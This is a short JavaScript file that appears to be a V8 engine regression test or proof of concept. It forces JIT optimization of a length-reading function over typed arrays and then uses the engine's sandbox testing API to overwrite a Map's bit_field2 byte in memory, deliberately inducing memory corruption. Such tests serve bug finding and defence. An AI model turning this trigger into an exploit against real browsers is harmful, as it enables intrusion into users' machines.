function CreateRAB(n, m) { return new ArrayBuffer(n, {maxByteLength: m}); }
function foo(val) { return val.length; }
let int8Arr = new Int8Array(new ArrayBuffer(16));
let rabInt32 = new Int32Array(CreateRAB(16, 40));
__native_PrepareFunctionForOptimization(foo);
foo(int8Arr);
foo(rabInt32);
new ArrayBuffer(4).transfer();
__native_OptimizeFunctionOnNextCall(foo);
foo(int8Arr);
const mem = new DataView(new Sandbox.MemoryView(0, 0x100000000));
const kMapBitField2Offset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdFor('MAP_TYPE'), 'bit_field2');
const mapAddr = mem.getUint32(Sandbox.getAddressOf(int8Arr), true) & ~1;
const bf2Off = mapAddr + kMapBitField2Offset;
const origBf2 = mem.getUint8(bf2Off);
mem.setUint8(bf2Off, origBf2 & 0x03);
foo(int8Arr);
